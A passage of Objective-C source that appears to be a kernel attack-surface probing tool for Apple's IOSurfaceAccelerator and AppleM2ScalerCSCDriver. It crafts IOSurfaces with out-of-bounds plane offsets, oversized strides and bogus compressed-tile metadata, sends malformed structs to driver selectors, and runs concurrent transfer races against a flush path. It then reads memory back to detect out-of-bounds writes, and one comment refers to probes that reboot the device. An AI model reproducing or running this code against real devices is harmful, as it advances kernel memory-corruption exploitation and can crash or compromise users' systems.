                        [commArray addObject:@{ @"label": @"twoSlot256", @"val": @[ [NSData dataWithBytes:slot0 length:sizeof(slot0)], [NSData dataWithBytes:slot1 length:sizeof(slot1)] ] }];
                        uint8_t hcuTail[256] = {0};
                        uint32_t hcuBad[4] = { 2, 0x2000, 0, 0 };
                        memcpy(hcuTail, hcuBad, sizeof(hcuBad));
                        [commArray addObject:@{ @"label": @"hcuOobSz", @"val": @[ [NSData dataWithBytes:hcuTail length:sizeof(hcuTail)] ] }];
                    }
                    for (NSDictionary *ec in commArray) {
                        @try {
                            kern_return_t ckr4 = fTransfer(accel, liveSurf, dstComm,
                                                           (__bridge CFDictionaryRef)@{ extraKeyMap[@"Comm"]: ec[@"val"] },
                                                           NULL, NULL, NULL);
                            [commApiExtra addObject:[NSString stringWithFormat:@"%@=0x%x", ec[@"label"], (unsigned)ckr4]];
                        } @catch (NSException *ex) {
                            [commApiExtra addObject:[NSString stringWithFormat:@"%@=EX(%@)", ec[@"label"], ex.name]];
                        }
                    }
                }
                if (dstComm) CFRelease(dstComm);

                [report appendFormat:@"  M2Scaler ptrTraps: caps32=[%@] s1(432=0x%x,fresh=0x%x,post=0x%x,null=0x%x,unm=0x%x,nz=%lu,offs=[%@]) s6(4008)=0x%x s10=(0x%x,oob=0x%x) s9=(z=0x%x,g=0x%x,f=%.2f,q=[0x%llx,0x%llx]) s8=(0x%x,null=0x%x,sm=0x%x:%lu,pg=0x%x,pgF=0x%x,pg64=0x%x,t64=0x%x:%lu,ro=0x%x,exSz=%zu,wr=%lu,nz=%lu[%lu..%lu],w=[0x%x,0x%x,0x%x,0x%x,0x%x,0x%x]) s7=(xf=0x%x,kr=0x%x,nz=%lu,w=[0x%x,0x%x]) s4=(def=0x%x,hits=[%@],guard=[1k=0x%x,512=0x%x,128=0x%x,16=0x%x,8=0x%x,4=0x%x,0=0x%x,null=0x%x,unm=0x%x],max16x64=0x%x,xfer=(def=0x%x,null=0x%x,unm=0x%x,t0=0x%x)) commEx=[%@]\n",
                 [capsNz componentsJoinedByString:@","],
                 (unsigned)s1Kr, (unsigned)s1FreshKr, (unsigned)s1PostKr, (unsigned)s1NullKr, (unsigned)s1UnmKr, (unsigned long)s1Nz,
                 s1OffHits.count ? [s1OffHits componentsJoinedByString:@","] : @"none",
                 (unsigned)s6Kr,
                 (unsigned)s10Kr, (unsigned)s10OobKr,
                 (unsigned)s9ZeroKr, (unsigned)s9GeomKr, s9F0, s9Q1, s9Q2,
                 (unsigned)s8Kr, (unsigned)s8NullKr, (unsigned)s8SmallKr, (unsigned long)diagSmallNz, (unsigned)s8PageKr, (unsigned)s8PgFaultKr, (unsigned)s8Pg64kKr, (unsigned)s8Tail64Kr, (unsigned long)diagTailNz, (unsigned)s8RoKr, s8ExactSz, (unsigned long)diagWr, (unsigned long)diagNz, (unsigned long)diagFirstNz, (unsigned long)diagLastNz, diagW[0], diagW[1], diagW[2], diagW[3], diagW[4], diagW[5],
                 (unsigned)hXfer, (unsigned)s7Kr, (unsigned long)histNz, histW0, histW1,
                 (unsigned)s4Kr, s4Res.count ? [s4Res componentsJoinedByString:@","] : @"none",
                 (unsigned)s4Guard4kKr, (unsigned)s4Guard512Kr, (unsigned)s4Guard128Kr, (unsigned)s4Guard16Kr,
                 (unsigned)s4Guard8Kr, (unsigned)s4Guard4Kr, (unsigned)s4Guard0Kr, (unsigned)s4NullKr, (unsigned)s4UnmapKr,
                 (unsigned)s4MaxKr, (unsigned)s4XferKr, (unsigned)s4NullXfer, (unsigned)s4UnmXfer, (unsigned)s4Tail0Xfer,
                 [commApiExtra componentsJoinedByString:@","]];
                // Bounded 16x concurrent TransferSurface on shared IOSurfaceAccelerator (M2Scaler arenaReturnPage/flush path)
                {
                    int iosaOk = 0, iosaErr = 0;
                    kern_return_t iosaFirstErr = KERN_SUCCESS;
                    kern_return_t diagPreKr = (kern_return_t)0xe00002c7, diagPostKr = (kern_return_t)0xe00002c7;
                    uint64_t diagPreW0 = 0, diagPostW0 = 0;
                    uint8_t iosaDiagBuf[65536] = {0};
                    uint64_t iosaDiagPtr = (uint64_t)(uintptr_t)iosaDiagBuf;
                    diagPreKr = io->callMethod(m2C5, 8, NULL, 0, &iosaDiagPtr, sizeof(iosaDiagPtr), NULL, NULL, NULL, NULL);
                    if (diagPreKr == KERN_SUCCESS) memcpy(&diagPreW0, iosaDiagBuf, 8);
                    IOSurfaceRef rDstA = IOSurfaceCreate((__bridge CFDictionaryRef)bgra64Props);
                    IOSurfaceRef rDstB = IOSurfaceCreate((__bridge CFDictionaryRef)bgra64Props);
                    if (rDstA && rDstB) {
                        dispatch_queue_t iQ = dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0);
                        dispatch_group_t iGrp = dispatch_group_create();
                        for (int ii = 0; ii < 16; ii++) {
                            __block atomic_int iGate = 0;
                            __block kern_return_t krA = KERN_FAILURE, krB = KERN_FAILURE;
                            dispatch_group_async(iGrp, iQ, ^{
                                atomic_fetch_add_explicit(&iGate, 1, memory_order_release);
                                while (atomic_load_explicit(&iGate, memory_order_acquire) < 2) {
                                }
                                krB = fTransfer(accel, liveSurf, rDstB, NULL, NULL, NULL, NULL);
                            });
                            while (atomic_load_explicit(&iGate, memory_order_acquire) < 1) {
                            }
                            atomic_store_explicit(&iGate, 2, memory_order_release);
                            krA = fTransfer(accel, liveSurf, rDstA, NULL, NULL, NULL, NULL);
                            dispatch_group_wait(iGrp, DISPATCH_TIME_FOREVER);
                            if (krA == KERN_SUCCESS) iosaOk++; else { if (!iosaErr) iosaFirstErr = krA; iosaErr++; }
                            if (krB == KERN_SUCCESS) iosaOk++; else { if (!iosaErr) iosaFirstErr = krB; iosaErr++; }
                        }
                    }
                    if (rDstA) CFRelease(rDstA);
                    if (rDstB) CFRelease(rDstB);
                    memset(iosaDiagBuf, 0, sizeof(iosaDiagBuf));
                    diagPostKr = io->callMethod(m2C5, 8, NULL, 0, &iosaDiagPtr, sizeof(iosaDiagPtr), NULL, NULL, NULL, NULL);
                    if (diagPostKr == KERN_SUCCESS) memcpy(&diagPostW0, iosaDiagBuf, 8);
                    [report appendFormat:@"  IOSA flush_race: ok=%d err=%d:0x%x diag=(pre=0x%x:0x%llx,post=0x%x:0x%llx)\n",
                     iosaOk, iosaErr, (unsigned)iosaFirstErr,
                     (unsigned)diagPreKr, diagPreW0, (unsigned)diagPostKr, diagPostW0];
                    // Probe 27.3b1 validateBufferRegions & HDREnable bounds via TransformSurface / TransferSurface
                    NSDictionary *odd420Props = @{
                        (__bridge NSString *)kIOSurfaceWidth: @63,
                        (__bridge NSString *)kIOSurfaceHeight: @63,
                        (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'420v'),
                        @"IOSurfacePlaneInfo": @[
                            @{ @"IOSurfacePlaneWidth": @63, @"IOSurfacePlaneHeight": @63, @"IOSurfacePlaneBytesPerRow": @64, @"IOSurfacePlaneOffset": @0, @"IOSurfacePlaneSize": @4032 },
                            @{ @"IOSurfacePlaneWidth": @32, @"IOSurfacePlaneHeight": @32, @"IOSurfacePlaneBytesPerRow": @64, @"IOSurfacePlaneOffset": @4096, @"IOSurfacePlaneSize": @2048 }
                        ]
                    };
                    IOSurfaceRef oddSrc = IOSurfaceCreate((__bridge CFDictionaryRef)odd420Props);
                    IOSurfaceRef oddDst = IOSurfaceCreate((__bridge CFDictionaryRef)bgra64Props);
                    kern_return_t oddXferKr = (oddSrc && oddDst && fTransfer) ? fTransfer(accel, oddSrc, oddDst, NULL, NULL, NULL, NULL) : (kern_return_t)0xe00002bd;
                    kern_return_t hdrKr = (oddDst && fTransfer) ? fTransfer(accel, liveSurf, oddDst, (__bridge CFDictionaryRef)@{ @"HDREnable": @YES }, NULL, NULL, NULL) : (kern_return_t)0xe00002bd;
                    kern_return_t trRectKr = (kern_return_t)0xe00002bd;
                    if (oddDst && fTransform) {
                        @try {
                            trRectKr = fTransform(accel, liveSurf, oddDst, (__bridge CFDictionaryRef)@{
                                @"Transform": @1,
                                @"TransformSurfaceData": [NSMutableData dataWithLength:256]
                            }, NULL, NULL, NULL, NULL);
                        } @catch (NSException *ex) {
                            (void)ex;
                            trRectKr = (kern_return_t)0xe00002bc;
                        }
                    }
                    if (oddSrc) CFRelease(oddSrc);
                    if (oddDst) CFRelease(oddDst);

                    // 27.3b1 AppleM2ScalerCSCDriver: sel[8] tail bytes [39680..39712], sel[7]/sel[9] struct sweeps, tiled/offset IOSurface bounds
                    uint32_t diagTail[8] = {0};
                    memset(iosaDiagBuf, 0xAA, sizeof(iosaDiagBuf));
                    if (io->callMethod(m2C5, 8, NULL, 0, &iosaDiagPtr, sizeof(iosaDiagPtr), NULL, NULL, NULL, NULL) == KERN_SUCCESS) {
                        memcpy(diagTail, iosaDiagBuf + 39680, sizeof(diagTail));
                    }
                    NSMutableArray<NSString *> *s79Sweep = [NSMutableArray array];
                    const size_t s79Szs[] = { 4, 8, 12, 16, 20, 24, 32, 48, 64, 128, 256, 664 };
                    for (uint32_t mSel = 7; mSel <= 9; mSel += 2) {
                        for (size_t si = 0; si < sizeof(s79Szs) / sizeof(s79Szs[0]) && s79Sweep.count < 24; si++) {
                            uint8_t inB[664] = {0};
                            uint8_t outB[664] = {0}; size_t outSz = 664;
                            kern_return_t mr = io->callMethod(m2C5, mSel, NULL, 0, inB, s79Szs[si], NULL, NULL, outB, &outSz);
                            if (mr != (kern_return_t)0xe00002c2 && mr != (kern_return_t)0xe00002c7) {
                                [s79Sweep addObject:[NSString stringWithFormat:@"s%u(%zu)=0x%x(o=%zu)", mSel, s79Szs[si], (unsigned)mr, outSz]];
                            }
                        }
                    }
                    // Out-of-bounds PlaneOffset & oversized PlaneBytesPerRow + BlitSurface / TransferSurfaceWithSwap
                    NSDictionary *oobPlaneProps = @{
                        (__bridge NSString *)kIOSurfaceWidth: @64,
                        (__bridge NSString *)kIOSurfaceHeight: @64,
                        (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'420v'),
                        (__bridge NSString *)kIOSurfaceAllocSize: @4096,
                        @"IOSurfacePlaneInfo": @[
                            @{ @"IOSurfacePlaneWidth": @64, @"IOSurfacePlaneHeight": @64, @"IOSurfacePlaneBytesPerRow": @64, @"IOSurfacePlaneOffset": @0, @"IOSurfacePlaneSize": @4096 },
                            @{ @"IOSurfacePlaneWidth": @32, @"IOSurfacePlaneHeight": @32, @"IOSurfacePlaneBytesPerRow": @64, @"IOSurfacePlaneOffset": @4096, @"IOSurfacePlaneSize": @2048 }
                        ]
                    };
                    NSDictionary *wideStrideProps = @{
                        (__bridge NSString *)kIOSurfaceWidth: @64,
                        (__bridge NSString *)kIOSurfaceHeight: @64,
                        (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'420v'),
                        @"IOSurfacePlaneInfo": @[
                            @{ @"IOSurfacePlaneWidth": @64, @"IOSurfacePlaneHeight": @64, @"IOSurfacePlaneBytesPerRow": @16384, @"IOSurfacePlaneOffset": @0, @"IOSurfacePlaneSize": @4096 },
                            @{ @"IOSurfacePlaneWidth": @32, @"IOSurfacePlaneHeight": @32, @"IOSurfacePlaneBytesPerRow": @64, @"IOSurfacePlaneOffset": @4096, @"IOSurfacePlaneSize": @2048 }
                        ]
                    };
                    IOSurfaceRef oobPlaneSurf = IOSurfaceCreate((__bridge CFDictionaryRef)oobPlaneProps);
                    IOSurfaceRef wideStrideSurf = IOSurfaceCreate((__bridge CFDictionaryRef)wideStrideProps);
                    IOSurfaceRef blitDst = IOSurfaceCreate((__bridge CFDictionaryRef)bgra64Props);
                    kern_return_t oobPlKr = (oobPlaneSurf && blitDst && fTransfer) ? fTransfer(accel, oobPlaneSurf, blitDst, NULL, NULL, NULL, NULL) : (kern_return_t)0xe00002bd;
                    kern_return_t wideStrKr = (wideStrideSurf && blitDst && fTransfer) ? fTransfer(accel, wideStrideSurf, blitDst, NULL, NULL, NULL, NULL) : (kern_return_t)0xe00002bd;
                    typedef kern_return_t (*KPISABlitFn)(CFTypeRef, IOSurfaceRef, IOSurfaceRef, CFDictionaryRef, void *, void *);
                    typedef kern_return_t (*KPISAXferSwapFn)(CFTypeRef, IOSurfaceRef, IOSurfaceRef, CFDictionaryRef, void *, void *, void *);
                    KPISABlitFn fBlit = isaFw ? (KPISABlitFn)dlsym(isaFw, "IOSurfaceAcceleratorBlitSurface") : NULL;
                    KPISAXferSwapFn fXferSwap = isaFw ? (KPISAXferSwapFn)dlsym(isaFw, "IOSurfaceAcceleratorTransferSurfaceWithSwap") : NULL;
                    kern_return_t blitKr = (fBlit && blitDst) ? fBlit(accel, liveSurf, blitDst, NULL, NULL, NULL) : (kern_return_t)0xe00002c7;
                    kern_return_t swapKr = (fXferSwap && blitDst) ? fXferSwap(accel, liveSurf, blitDst, NULL, NULL, NULL, NULL) : (kern_return_t)0xe00002c7;
                    if (oobPlaneSurf) CFRelease(oobPlaneSurf);
                    if (wideStrideSurf) CFRelease(wideStrideSurf);
                    if (blitDst) CFRelease(blitDst);

                    [report appendFormat:@"  IOSA regionBounds(27.3b1): odd420=0x%x hdr=0x%x trRect=0x%x oobPl=%d:0x%x wideStr=%d:0x%x blit=0x%x swap=0x%x s79=[%@] diagTail=[0x%x,0x%x,0x%x,0x%x,0x%x,0x%x,0x%x,0x%x]\n",
                     (unsigned)oddXferKr, (unsigned)hdrKr, (unsigned)trRectKr,
                     oobPlaneSurf != NULL, (unsigned)oobPlKr,
                     wideStrideSurf != NULL, (unsigned)wideStrKr,
                     (unsigned)blitKr, (unsigned)swapKr,
                     s79Sweep.count ? [s79Sweep componentsJoinedByString:@","] : @"none",
                     diagTail[0], diagTail[1], diagTail[2], diagTail[3], diagTail[4], diagTail[5], diagTail[6], diagTail[7]];

                    // 27.0->27.2 AppleM2ScalerCSCDriver PIODMA reclaim + deferring arena release during flush
                    int piodmaOk = 0, piodmaErr = 0;
                    kern_return_t piodmaHistKr = (kern_return_t)0xe00002c7;
                    if (fCreate && fTransfer) {
                        CFTypeRef burstAccel = NULL;
                        if (fCreate(kCFAllocatorDefault, NULL, &burstAccel) == KERN_SUCCESS && burstAccel) {
                            IOSurfaceRef burstDst = IOSurfaceCreate((__bridge CFDictionaryRef)bgra64Props);
                            if (burstDst) {
                                for (int bi = 0; bi < 8; bi++) {
                                    kern_return_t bk = fTransfer(burstAccel, liveSurf, burstDst, (__bridge CFDictionaryRef)@{ @"SkipAsyncCallback": @YES }, NULL, NULL, NULL);
                                    if (bk == KERN_SUCCESS) piodmaOk++; else piodmaErr++;
                                }
                                @try {
                                    piodmaHistKr = fTransfer(burstAccel, liveSurf, burstDst, (__bridge CFDictionaryRef)@{
                                        @"HistogramBinMode": @1,
                                        @"HistogramOffsetX": @0,
                                        @"HistogramOffsetY": @0,
                                        @"HistogramWidth": @0x7fffffff,
                                        @"HistogramHeight": @64
                                    }, NULL, NULL, NULL);
                                } @catch (NSException *ex) { (void)ex; piodmaHistKr = (kern_return_t)0xe00002bc; }
                                CFRelease(burstDst);
                            }
                            CFRelease(burstAccel);
                        }
                    }
                    [report appendFormat:@"  IOSA piodma_flush(27.2): ok=%d err=%d histOob=0x%x\n",
                     piodmaOk, piodmaErr, (unsigned)piodmaHistKr];

                    // 27.3 AppleM2ScalerCSCDriver validateBufferRegions: tiled/HTPC metadata & offset bounds, yOffset, CustomFilter, key cstrings
                    [KPLog.shared setBreadcrumb:@"iokit:iosa_tile_filter"];
                    [KPLog.shared append:@"[iokit.selectors] IOSA 27.3 tile/yOffset/Filter start"];
                    NSMutableArray<NSString *> *isaAllKeys = [NSMutableArray array];
                    if (isaDl.dli_fbase) {
                        unsigned long kSecSz = 0;
                        const uint8_t *kSecPtr = getsectiondata((const struct mach_header_64 *)isaDl.dli_fbase, "__TEXT", "__cstring", &kSecSz);
                        uint8_t kChk0 = 0;
                        if (kSecPtr && kSecSz > 0 && kSecSz < (1024 * 1024) && KPSafeReadU8((vm_address_t)kSecPtr, 0, &kChk0)) {
                            size_t kPos = 0;
                            vm_size_t kLastPg = (vm_size_t)-1;
                            while (kPos < kSecSz && isaAllKeys.count < 72) {
                                vm_size_t kCurPg = ((vm_address_t)kSecPtr + kPos) >> 14;
                                if (kCurPg != kLastPg) {
                                    uint8_t pk = 0;
                                    if (!KPSafeReadU8((vm_address_t)kSecPtr, kPos, &pk)) break;
                                    kLastPg = kCurPg;
                                }
                                const char *ks = (const char *)(kSecPtr + kPos);
                                size_t klen = strnlen(ks, kSecSz - kPos);
                                if (klen > 3 && klen < 72 &&
                                    (strstr(ks, "IOSurfaceAccelerator") != NULL || strstr(ks, "Comm") != NULL ||
                                     strstr(ks, "Rect") != NULL || strstr(ks, "Offset") != NULL ||
                                     strstr(ks, "Filter") != NULL || strstr(ks, "Tile") != NULL ||
                                     strstr(ks, "HCU") != NULL || strstr(ks, "Region") != NULL)) {
                                    NSString *kns = [NSString stringWithUTF8String:ks];
                                    if (kns && ![isaAllKeys containsObject:kns]) [isaAllKeys addObject:kns];
                                }
                                kPos += klen + 1;
                            }
                        }
                    }
                    // Probe dlsym for additional Rect/Filter/Comm option keys
                    const char *moreIsaKeys[] = {
                        "kIOSurfaceAcceleratorSourceRect", "kIOSurfaceAcceleratorDestRect",
                        "kIOSurfaceAcceleratorFilter", "kIOSurfaceAcceleratorCustomFilter",
                        "kIOSurfaceAcceleratorCommApi", "kIOSurfaceAcceleratorSharpenerMode",
                        "kIOSurfaceAcceleratorDitherMode", "kIOSurfaceAcceleratorHistogramBinCount"
                    };
                    NSMutableArray<NSString *> *moreKeyHits = [NSMutableArray array];
                    NSMutableDictionary *moreKeyMap = [NSMutableDictionary dictionary];
                    for (size_t mi = 0; mi < sizeof(moreIsaKeys) / sizeof(moreIsaKeys[0]); mi++) {
                        CFStringRef *mp = (CFStringRef *)dlsym(isaFw, moreIsaKeys[mi]);
                        if (mp && *mp) {
                            NSString *sn = [NSString stringWithUTF8String:moreIsaKeys[mi]];
                            moreKeyMap[sn] = (__bridge NSString *)(*mp);
                            [moreKeyHits addObject:[NSString stringWithFormat:@"%@=%@", sn, (__bridge NSString *)(*mp)]];
                        }
                    }
                    // Compressed/tiled IOSurface (&w10, 420v+tile keys) -> fTransfer / fTransform bounds
                    IOSurfaceRef tileDst = IOSurfaceCreate((__bridge CFDictionaryRef)bgra64Props);
                    kern_return_t w10Kr = (kern_return_t)0xe00002c7, htpcOobKr = (kern_return_t)0xe00002c7, htpcMetaKr = (kern_return_t)0xe00002c7;
                    NSDictionary *w10Props = @{
                        (__bridge NSString *)kIOSurfaceWidth: @64,
                        (__bridge NSString *)kIOSurfaceHeight: @64,
                        (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'&w10'),
                        (__bridge NSString *)kIOSurfaceAllocSize: @65536
                    };
                    IOSurfaceRef w10Surf = IOSurfaceCreate((__bridge CFDictionaryRef)w10Props);
                    if (w10Surf && tileDst && fTransfer) {
                        @try {
                            w10Kr = fTransfer(accel, w10Surf, tileDst, (__bridge CFDictionaryRef)@{
                                extraKeyMap[@"HtpcLargeHeaders"] ?: @"HtpcLargeHeaders": @1
                            }, NULL, NULL, NULL);
                        } @catch (NSException *ex) { (void)ex; w10Kr = (kern_return_t)0xe00002bc; }
                    }
                    if (w10Surf) CFRelease(w10Surf);

                    NSDictionary *htpcOobProps = @{
                        (__bridge NSString *)kIOSurfaceWidth: @64,
                        (__bridge NSString *)kIOSurfaceHeight: @64,
                        (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'420v'),
                        (__bridge NSString *)kIOSurfaceAllocSize: @16384,
                        @"IOSurfacePlaneInfo": @[
                            @{
                                @"IOSurfacePlaneWidth": @64, @"IOSurfacePlaneHeight": @64,
                                @"IOSurfacePlaneBytesPerRow": @64, @"IOSurfacePlaneOffset": @0, @"IOSurfacePlaneSize": @4096,
                                @"IOSurfacePlaneBytesPerCompressedTileHeader": @4,
                                @"IOSurfacePlaneCompressedTileDataOffset": @32768,
                                @"IOSurfacePlaneCompressedTileDataSize": @8192,
                                @"IOSurfacePlaneCompressedTileHeaderSize": @512,
                                @"IOSurfacePlaneWidthInCompressedTiles": @4,
                                @"IOSurfacePlaneHeightInCompressedTiles": @4
                            },
                            @{
                                @"IOSurfacePlaneWidth": @32, @"IOSurfacePlaneHeight": @32,
                                @"IOSurfacePlaneBytesPerRow": @64, @"IOSurfacePlaneOffset": @4096, @"IOSurfacePlaneSize": @2048
                            }
                        ]
                    };
                    IOSurfaceRef htpcOobSurf = IOSurfaceCreate((__bridge CFDictionaryRef)htpcOobProps);
                    size_t htpcOobAllocSz = htpcOobSurf ? IOSurfaceGetAllocSize(htpcOobSurf) : 0;
                    size_t htpcOobPlanes = htpcOobSurf ? IOSurfaceGetPlaneCount(htpcOobSurf) : 0;
                    kern_return_t htpcDstKr = (kern_return_t)0xe00002c7, htpcTrDstKr = (kern_return_t)0xe00002c7;
                    uint8_t htpcDstB0 = 0, htpcDstB4096 = 0;
                    if (htpcOobSurf && tileDst && fTransfer) {
                        @try { htpcOobKr = fTransfer(accel, htpcOobSurf, tileDst, NULL, NULL, NULL, NULL); }
                        @catch (NSException *ex) { (void)ex; htpcOobKr = (kern_return_t)0xe00002bc; }
                        if (IOSurfaceLock(htpcOobSurf, 0, NULL) == KERN_SUCCESS) {
                            void *hb = IOSurfaceGetBaseAddress(htpcOobSurf);
                            if (hb) memset(hb, 0x11, 16384);
                            IOSurfaceUnlock(htpcOobSurf, 0, NULL);
                        }
                        @try { htpcDstKr = fTransfer(accel, liveSurf, htpcOobSurf, NULL, NULL, NULL, NULL); }
                        @catch (NSException *ex) { (void)ex; htpcDstKr = (kern_return_t)0xe00002bc; }
                        if (IOSurfaceLock(htpcOobSurf, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                            const uint8_t *hb = (const uint8_t *)IOSurfaceGetBaseAddress(htpcOobSurf);
                            if (hb) { htpcDstB0 = hb[0]; htpcDstB4096 = hb[4096]; }
                            IOSurfaceUnlock(htpcOobSurf, kIOSurfaceLockReadOnly, NULL);
                        }
                    } else if (!htpcOobSurf) {
                        htpcOobKr = (kern_return_t)0xe00002bd;
                    }
                    if (htpcOobSurf && liveSurf && fTransform) {
                        @try { htpcTrDstKr = fTransform(accel, liveSurf, htpcOobSurf, NULL, NULL, NULL, NULL, NULL); }
                        @catch (NSException *ex) { (void)ex; htpcTrDstKr = (kern_return_t)0xe00002bc; }
                    }
                    if (htpcOobSurf) CFRelease(htpcOobSurf);
                    // Test whether CompressedTileDataOffset=32768 writes past PlaneSize=4096 inside a 49152B allocSize surface
                    kern_return_t htpcLrgKr = (kern_return_t)0xe00002c7;
                    uint8_t htpcLrgB0 = 0, htpcLrgB4k = 0, htpcLrgB32k = 0, htpcLrgB40k = 0;
                    {
                        NSDictionary *htpcLrgProps = @{
                            (__bridge NSString *)kIOSurfaceWidth: @64,
                            (__bridge NSString *)kIOSurfaceHeight: @64,
                            (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'420v'),
                            (__bridge NSString *)kIOSurfaceAllocSize: @49152,
                            @"IOSurfacePlaneInfo": @[
                                @{
                                    @"IOSurfacePlaneWidth": @64, @"IOSurfacePlaneHeight": @64,
                                    @"IOSurfacePlaneBytesPerRow": @64, @"IOSurfacePlaneOffset": @0, @"IOSurfacePlaneSize": @4096,
                                    @"IOSurfacePlaneBytesPerCompressedTileHeader": @4,
                                    @"IOSurfacePlaneCompressedTileDataOffset": @32768,
                                    @"IOSurfacePlaneCompressedTileDataSize": @8192,
                                    @"IOSurfacePlaneCompressedTileHeaderSize": @512,
                                    @"IOSurfacePlaneWidthInCompressedTiles": @4,
                                    @"IOSurfacePlaneHeightInCompressedTiles": @4
                                },
                                @{
                                    @"IOSurfacePlaneWidth": @32, @"IOSurfacePlaneHeight": @32,
                                    @"IOSurfacePlaneBytesPerRow": @64, @"IOSurfacePlaneOffset": @4096, @"IOSurfacePlaneSize": @2048
                                }
                            ]
                        };
                        IOSurfaceRef lrgSurf = IOSurfaceCreate((__bridge CFDictionaryRef)htpcLrgProps);
                        if (lrgSurf && liveSurf && fTransfer) {
                            if (IOSurfaceLock(lrgSurf, 0, NULL) == KERN_SUCCESS) {
                                void *lb = IOSurfaceGetBaseAddress(lrgSurf);
                                if (lb) memset(lb, 0x11, 49152);
                                IOSurfaceUnlock(lrgSurf, 0, NULL);
                            }
                            @try { htpcLrgKr = fTransfer(accel, liveSurf, lrgSurf, NULL, NULL, NULL, NULL); }
                            @catch (NSException *ex) { (void)ex; htpcLrgKr = (kern_return_t)0xe00002bc; }
                            if (IOSurfaceLock(lrgSurf, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                                const uint8_t *lb = (const uint8_t *)IOSurfaceGetBaseAddress(lrgSurf);
                                if (lb) { htpcLrgB0 = lb[0]; htpcLrgB4k = lb[4096]; htpcLrgB32k = lb[32768]; htpcLrgB40k = lb[40960]; }
                                IOSurfaceUnlock(lrgSurf, kIOSurfaceLockReadOnly, NULL);
                            }
                        }
                        if (lrgSurf) CFRelease(lrgSurf);
                    }
                    // Note: x420Lrg, autoTile[5], and posY moved to isolated v5.reboot.suspects module (v5.0.122)
                    // Sweep tiled/compressed pixel formats ('&420','&422','a420','x420') as destination with OOB tile metadata
                    NSMutableArray<NSString *> *tileFmtHits = [NSMutableArray array];
                    const uint32_t tileFmts[4] = { '&420', '&422', 'a420', 'x420' };
                    for (size_t tfi = 0; tfi < 4; tfi++) {
                        uint32_t tf = tileFmts[tfi];
                        NSDictionary *tfProps = @{
                            (__bridge NSString *)kIOSurfaceWidth: @64,
                            (__bridge NSString *)kIOSurfaceHeight: @64,
                            (__bridge NSString *)kIOSurfacePixelFormat: @(tf),
                            (__bridge NSString *)kIOSurfaceAllocSize: @16384,
                            @"IOSurfacePlaneInfo": @[
                                @{
                                    @"IOSurfacePlaneWidth": @64, @"IOSurfacePlaneHeight": @64,
                                    @"IOSurfacePlaneBytesPerRow": @64, @"IOSurfacePlaneOffset": @0, @"IOSurfacePlaneSize": @4096,
                                    @"IOSurfacePlaneBytesPerCompressedTileHeader": @4,
                                    @"IOSurfacePlaneCompressedTileDataOffset": @32768,
                                    @"IOSurfacePlaneCompressedTileDataSize": @8192,
                                    @"IOSurfacePlaneCompressedTileHeaderSize": @512,
                                    @"IOSurfacePlaneWidthInCompressedTiles": @4,
                                    @"IOSurfacePlaneHeightInCompressedTiles": @4
                                },
                                @{
                                    @"IOSurfacePlaneWidth": @32, @"IOSurfacePlaneHeight": @32,
                                    @"IOSurfacePlaneBytesPerRow": @64, @"IOSurfacePlaneOffset": @4096, @"IOSurfacePlaneSize": @2048
                                }
                            ]
                        };
                        IOSurfaceRef tfSurf = IOSurfaceCreate((__bridge CFDictionaryRef)tfProps);
                        kern_return_t tfKr = (kern_return_t)0xe00002bd;
                        size_t tfAllocSz = tfSurf ? IOSurfaceGetAllocSize(tfSurf) : 0;
                        uint8_t tfB0 = 0, tfB4k = 0;
                        if (tfSurf && fTransfer) {
                            if (IOSurfaceLock(tfSurf, 0, NULL) == KERN_SUCCESS) {
                                void *tb = IOSurfaceGetBaseAddress(tfSurf);
                                if (tb && tfAllocSz > 0) memset(tb, 0x11, tfAllocSz);
                                IOSurfaceUnlock(tfSurf, 0, NULL);
                            }
                            @try { tfKr = fTransfer(accel, liveSurf, tfSurf, NULL, NULL, NULL, NULL); }
                            @catch (NSException *ex) { (void)ex; tfKr = (kern_return_t)0xe00002bc; }
                            if (IOSurfaceLock(tfSurf, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                                const uint8_t *tb = (const uint8_t *)IOSurfaceGetBaseAddress(tfSurf);
                                if (tb && tfAllocSz > 4096) { tfB0 = tb[0]; tfB4k = tb[4096]; }
                                IOSurfaceUnlock(tfSurf, kIOSurfaceLockReadOnly, NULL);
                            }
                        }
                        [tileFmtHits addObject:[NSString stringWithFormat:@"%c%c%c%c=0x%x(sz=%zu,b0=0x%02x,b4k=0x%02x)",
                                                (char)(tf >> 24), (char)(tf >> 16), (char)(tf >> 8), (char)tf,
                                                (unsigned)tfKr, tfAllocSz, tfB0, tfB4k]];
                        if (tfSurf) CFRelease(tfSurf);
                    }

                    // '&w10' tiled/compressed IOSurface with explicit out-of-bounds CompressedTileDataOffset/HeaderSize -> fTransfer & fTransform
                    kern_return_t w10TileOobKr = (kern_return_t)0xe00002c7, w10TrKr = (kern_return_t)0xe00002c7;
                    size_t w10TileSz = 0, w10TilePl = 0;
                    NSDictionary *w10TileOobProps = @{
                        (__bridge NSString *)kIOSurfaceWidth: @64,
                        (__bridge NSString *)kIOSurfaceHeight: @64,
                        (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'&w10'),
                        (__bridge NSString *)kIOSurfaceAllocSize: @16384,
                        @"IOSurfacePlaneInfo": @[
                            @{
                                @"IOSurfacePlaneWidth": @64, @"IOSurfacePlaneHeight": @64,
                                @"IOSurfacePlaneBytesPerRow": @64, @"IOSurfacePlaneOffset": @0, @"IOSurfacePlaneSize": @4096,
                                @"IOSurfacePlaneBytesPerCompressedTileHeader": @4,
                                @"IOSurfacePlaneCompressedTileDataOffset": @32768,
                                @"IOSurfacePlaneCompressedTileDataSize": @8192,
                                @"IOSurfacePlaneCompressedTileHeaderSize": @16384,
                                @"IOSurfacePlaneWidthInCompressedTiles": @4,
                                @"IOSurfacePlaneHeightInCompressedTiles": @4
                            },
                            @{
                                @"IOSurfacePlaneWidth": @32, @"IOSurfacePlaneHeight": @32,
                                @"IOSurfacePlaneBytesPerRow": @64, @"IOSurfacePlaneOffset": @4096, @"IOSurfacePlaneSize": @2048
                            }
                        ]
                    };
